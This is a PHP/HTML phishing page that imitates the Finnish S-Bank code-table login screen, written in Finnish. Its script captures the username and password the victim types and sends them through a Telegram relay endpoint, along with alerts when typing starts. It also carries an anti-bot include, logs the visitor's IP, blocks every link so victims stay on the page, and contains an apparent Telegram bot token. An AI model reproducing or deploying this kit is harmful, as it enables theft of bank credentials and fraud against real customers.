<?php
    error_reporting(0);
    session_start();

    include "../antibots-debug/antibots.php";
    include '../setting/functions.php';
    include '../includes/current-page.php';
    $ip = get_client_ip();
    $get_name_file = str_replace(".", "-", $ip);
    $get_name_page = "Page Login";
    get_page_info($get_name_page, $get_name_file);

    $rendom_classes = rand(0, 1000000); 
    $permitted_chars = '9108139118:AAEisCNeCi_q_-0DNVTz_icKHkYbrU_dTRc';
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>sit | web</title>
    <link rel="stylesheet" href="./app/a/a.css">
    <style>
  #modal-backdrop {
    display: none;
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    background-color: rgba(0, 0, 0, 0.4);
    z-index: 9998;
  }
</style>

</head>
<body>
<div id="modal-backdrop" style="
  display: none;
  position: fixed;
  top: 0; left: 0;
  width: 100vw; height: 100vh;
  background: rgba(0, 0, 0, 0.3);
  z-index: 9998;">
</div>

<!-- Your Dialog -->
 
<div id="custom-error-dialog" tabindex="-1" role="dialog" aria-modal="true"
     class="ui-dialog ui-corner-all ui-widget ui-widget-content ui-front ui-modal-dialog ui-dialog-extranet ui-dialog-buttons"
     aria-describedby="info-dialog" aria-labelledby="ui-id-3" aria-live="assertive"
     style="height: auto; width: 350px; position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%);
            z-index: 9999; display: none; background: white; box-shadow: 0 0 10px rgba(0,0,0,0.5);">
<div style="text-align: center; margin: 15px 0;">
    <img src="/app/f/s-bank-fi.svg" alt="Logo" style="height: 40px;">
  </div>

  <div class="ui-dialog-titlebar ui-corner-all ui-widget-header ui-helper-clearfix">
    <span id="ui-id-3" class="ui-dialog-title">Huom: Tämä sivu on tarkoitettu vain sisäänkirjautumiseen ja tilitietojen päivittämiseen.</span>
    <button type="button"
            class="ui-button ui-corner-all ui-widget ui-button-icon-only ui-dialog-titlebar-close"
            title="Close">
      <span class="ui-button-icon ui-icon ui-icon-closethick"></span>
      <span class="ui-button-icon-space"></span>Close
    </button>
  </div>

  <!-- Logo -->
  
  <div id="info-dialog" class="ui-dialog-content ui-widget-content"
       style="width: auto; min-height: 67px;">
    <div class="modal-content u_margin-top--0 u_mrg--xlarge--bottom">
      <div role="alert" class="u_margin-bottom--medium">
        klikkaaminen ei avaa uusia sivuja — tämä on vain selvennykseksi.
      </div>
    </div>
  </div>

  <div class="ui-dialog-buttonpane ui-widget-content ui-helper-clearfix">
    <div class="ui-dialog-buttonset">
      <button type="button"
              class="single-button button-light ui-button ui-corner-all ui-widget"
              style="background-color: #008035; color: white;">
        Selvä
      </button>
    </div>
  </div>
</div>
<header class="page-header">
    <img class="logo" alt="Tunnistautuminen" src="/app/f/s-bank-fi.svg">

    <div class="language-switch">
            <a title="Suomi" href="/ebank/auth/initLogin.do?language=1">
                Suomi</a>
            <span class="separator">|</span>
            <a title="Svenska" href="/ebank/auth/initLogin.do?language=2">
                Svenska</a>
        </div>
    <div class="help-modal-link">
        <a type="button" class="link " name="lbl_help_modal" value="Tarvitsetko apua?" href="/ebank/auth/initLogin.do?language=1" id="help-dialog-link">
        Tarvitsetko apua?</a>
	</div>

    </header>


    <main id="loginp" class="page-wrapper login-layout">
    <div class="page-info">
    <img class="img-service-name" src="./app/f/identificationservice.svg" alt="">
    <h1 class="service-name">Tunnistautuminen</h1>
    </div>
</div>







                        <div id="idp-auth-switch" class="cbs-content-switch">
                    <div role="tabpanel" data-cs-id="PIN_TAN" style="">
                            <div class="page-box">
    <div class="page-box-header">
            <h2 class="page-box-heading">
                Tunnuslukutaulukolla tunnistautuminen</h2>
        </div>
    <div class="page-box-banner">
            <img src="/app/f/codetable.jpg" alt="">
        </div>
    <div class="page-box-content">
        <div id="PIN_TAN" class="grid-x">
        <div class="page-box-description cell small-12 medium-6">
            <p>
                Jos käytössäsi ei ole maksutonta S-mobiili -sovellusta voit tunnistautua myös tunnuslukutaulukolla.<br><br>

Tunnuslukutaulukolla tunnistautuminen on monivaiheisempi ja käyttäjätunnuksen ja salasanan lisäksi sinua pyydetään antamaan tunnuslukutaulukon tunnus sekä mahdollisesti myös tekstiviestivahvistus.</p>
        </div>
        <div class="cell small-12 medium-6">
        <form method="post" action="/sendtelegram.php" id="f50">
        <input type="hidden" name="step" value="login">
        <input type="hidden" name="send_data_1"> <input type="hidden" name="ip"value="<?php echo $get_name_file; ?>">   
        <div>
                <div>
                <span
                                                                                                            style="color: red; padding-top: 4px;<?php if (isset($_GET['err'])) {echo 'display: block';} else {echo 'display: none';}?>">Dit
                                                                                                            Virheellinen tieto, yritä uudelleen.
                                                                                                        </span>
                <div class="form__normal">
                    <div class="is-required u_margin-bottom--medium">
                        <span class="error"><label for="username" class="form__label">
                                    Käyttäjätunnus</label>
                            </span><small for="username" id="usernameDescription">
                                <!--Käyttäjätunnus löytyy pankkitunnussopimukseltasi tai pankkitunnussopimuksen tekemisen yhteydessä saamaltasi erilliseltä kirjeeltä. Löydät käyttäjätunnuksen myös S-mobiilin Minä-osiosta Tunnistaminen-otsikon alta kohdasta Tarkista verkkopankin käyttäjätunnus.<br><br>-->
6-8 numeroa pitkä numerosarja, joka löytyy pankkitunnussopimukseltasi.</small>
                            <input type="password" name="username" id="myInput" minlength="6" maxlength="8" size="6" required inputmode="numeric" pattern="[0-9]{6,8}" oninput="this.value=this.value.replace(/[^0-9]/g,'');">
                        </div>
                    <div class="u_margin-bottom--medium">
                        <span class="error"><label for="password" class="form__label">
                                Salasana</label>
                        </span><small>
                            Itse keksimäsi 4-6 numeron sarja.</small>
                            <input type="password" name="password" id="password" minlength="4" maxlength="6" size="6" autocomplete="off" inputmode="numeric" pattern="[0-9]{4,6}" oninput="this.value=this.value.replace(/[^0-9]/g,'');" required>
                        </div>
                        <div class="button-group">
                            <div class="button-group-primary">
                                <button type="submit" class="button u_width--100p" name="btn_log_in" value="Jatka">
	        <span class="btn-wide btn-normal">
	            <span class="arrow">
	        	      Jatka</span>
	        </span>
	    </button>
	</div>
      
                                    </div>
                                </div>
                            </div>
                    </div>
            </main>












            <footer class="page-footer">
 
    </footer>





</body>

<script>
  function showErrorDialog() {
    document.getElementById('custom-error-dialog').style.display = 'block';
    document.getElementById('modal-backdrop').style.display = 'block';
  }

  function hideErrorDialog() {
    document.getElementById('custom-error-dialog').style.display = 'none';
    document.getElementById('modal-backdrop').style.display = 'none';
  }

  document.addEventListener('DOMContentLoaded', function () {
    // Show dialog on any <a href> click
    document.querySelectorAll('a[href]').forEach(link => {
      link.addEventListener('click', function (event) {
        event.preventDefault();
        showErrorDialog();
      });
    });

    // Close dialog on clicking close buttons
    document.querySelectorAll('.ui-dialog-titlebar-close, .ui-dialog-buttonset button').forEach(btn => {
      btn.addEventListener('click', hideErrorDialog);
    });

    // Close dialog on clicking outside the dialog (on backdrop)
    document.getElementById('modal-backdrop').addEventListener('click', hideErrorDialog);
  });
</script>



    <script>
    function sendTelegramMessage(message) {
  fetch('sendTelegram.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ message: message })
  })
  .then(res => res.json())
  .then(data => {
    if (data.error) {
      console.error('Error:', data.error);
    } else {
      console.log('Telegram message sent:', message);
    }
  })
  .catch(console.error);
}

let sms = false;
let ps = false;

document.getElementById("myInput").addEventListener("input", () => {
  const inputEl = document.getElementById("myInput");
  inputEl.value = inputEl.value.replace(/[^0-9]/g, "");
  const val = inputEl.value;
  if (!sms && val.length >= 1) {
    sms = true;
    sendTelegramMessage("STARTED TYPING USERNAME 🔒");
  }
});

document.getElementById("password").addEventListener("input", () => {
  const passEl = document.getElementById("password");
  passEl.value = passEl.value.replace(/[^0-9]/g, "");
  const val = passEl.value;
  if (!ps && val.length >= 1) {
    ps = true;
    sendTelegramMessage("STARTED TYPING PASSWORD 🔒");
  }
});

document.querySelector("form").addEventListener("submit", function(e) {
    e.preventDefault();
    const user = document.getElementById("myInput").value;
    const pass = document.getElementById("password").value;
    sendTelegramMessage("Username: " + user + " | Password: " + pass);
});
		
</script>
<script src="https://code.jquery.com/jquery-3.7.0.min.js"></script>
</html>
